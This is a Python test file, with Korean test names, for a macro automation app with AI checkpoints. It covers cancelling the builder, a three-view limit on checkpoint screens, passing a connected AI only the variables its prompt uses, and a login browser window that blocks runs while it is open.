# ---------------------------------------------------------------- ㉟ 말로 만들기 취소
def test_말로_만들기는_도중에_취소할_수_있다():
    import threading
    from backend.headless_judge import JudgeError
    from backend.nl_builder import BuilderError
    from tests.test_nl_builder import _setup
    builder, _store, _asked = _setup([])
    started = threading.Event()

    def slow(exe, prompt, schema, png, workdir, timeout, job, model=""):
        started.set()
        job.cancelled.wait(10)
        raise JudgeError("provider_error", "판단이 취소되었습니다.")
    builder.judge.json_askers["claude_cli"] = slow
    result = {}

    def run():
        try:
            builder.draft_create("claude_cli", "출근")
        except BuilderError as exc:
            result["code"] = exc.code
    worker = threading.Thread(target=run)
    worker.start()
    assert started.wait(5)
    assert builder.cancel()["cancelled"] == 1
    worker.join(5)
    assert result.get("code") == "cancelled"


# ---------------------------------------------------------------- ㊶ 판단 화면 다시 보기(최대 3번)
def test_AI는_판단_지점_화면을_다시_볼_수_있되_횟수에_한도가_있다():
    import os
    from backend.agent_runtime import AgentRuntime
    from macro_core import MacroEngine
    from tests.test_typed_judgment import CHOICE_STEPS, _macro, _recording_engine
    with tempfile.TemporaryDirectory() as folder:
        _data, path = _macro(CHOICE_STEPS, folder)
        main = MacroEngine()
        main.load_from_file(path)
        runtime = AgentRuntime(folder, os.path.join(folder, "assets"),
                               engine_factory=lambda **kw: _recording_engine([], **kw))
        run = runtime.start_run("current", main)
        waiting = runtime.wait_for_run(run["run_id"], 5)
        rid = run["run_id"]
        assert runtime.claim_checkpoint_view(rid)["already_delivered"] is False
        again = runtime.claim_checkpoint_view(rid)
        assert again["already_delivered"] is True and again["views_left"] == 2     # 그냥 다시 부르면 안 준다
        assert runtime.claim_checkpoint_view(rid, refresh=True)["already_delivered"] is False
        assert runtime.claim_checkpoint_view(rid, refresh=True)["already_delivered"] is False
        assert runtime.claim_checkpoint_view(rid, refresh=True)["already_delivered"] is True   # 3번 다 썼다
        assert "_view_count" not in runtime.get_run(rid)["checkpoint"]
        runtime.submit_decision(rid, waiting["checkpoint"]["checkpoint_id"], value="#1042")
        runtime.wait_for_run(rid, 5)


# ---------------------------------------------------------------- ㊴ 연결된 AI에는 질문에 쓴 변수 값만
def test_연결된_AI에게는_질문에_쓴_변수_값만_가고_이름은_다_간다():
    engine, cond = _judge_engine(["connected_agent"], 상품="우유", 비밀메모="개인적인 글", 수량=3.0)
    cond["agent_prompt"] = "${상품}이 품절인가요?"
    seen = []

    def ai(p):
        if p:
            seen.append(p)
            engine.receive_agent_decision(p["checkpoint_id"], True, "", executor="connected_agent")
    engine.agent_checkpoint_callback = ai
    engine._request_judgment(cond)
    assert seen[0]["variables"] == {"상품": "우유"}
    assert seen[0]["variable_names"] == sorted(["상품", "비밀메모", "수량"])


# ---------------------------------------------------------------- ⑧-남은 것: 미리 로그인해 두는 Edge 창
def test_로그인용_Edge_창은_열려_있는_동안_실행을_막고_닫으면_풀린다(monkeypatch):
    import threading
    import backend.managed_browser as mb
    import backend.server as srv

    class FakeContext:
        def __init__(self):
            self.pages = ["page"]

    class FakeRunner:
        instances = []

        def __init__(self):
            self._context = FakeContext()
            self.closed = threading.Event()
            self.visited = []
            FakeRunner.instances.append(self)

        def _page(self):
            runner = self

            class Page:
                def goto(self, url, **_kw):
                    runner.visited.append(url)
            return Page()

        def close(self):
            self.closed.set()

    class Window:
        headers = {"origin": "http://127.0.0.1:8000"}
    monkeypatch.setattr(mb, "ManagedBrowserRunner", FakeRunner)
    monkeypatch.setattr(srv, "_not_desktop_window", lambda request: None)
    opened = srv.local_managed_browser_login(srv.ManagedLoginRequest(url="mail.example.com"), Window())
    assert opened["status"] == "ok"
    assert FakeRunner.instances[-1].visited == ["https://mail.example.com"]
    assert srv._login_browser_active() is True
    assert srv._auxiliary_input_conflict()[0] == "login_browser_open"           # 실행을 막는다
    closed = srv.local_managed_browser_login_close(Window())
    assert closed["open"] is False and FakeRunner.instances[-1].closed.is_set()
    assert srv._auxiliary_input_conflict() is None or srv._auxiliary_input_conflict()[0] != "login_browser_open"
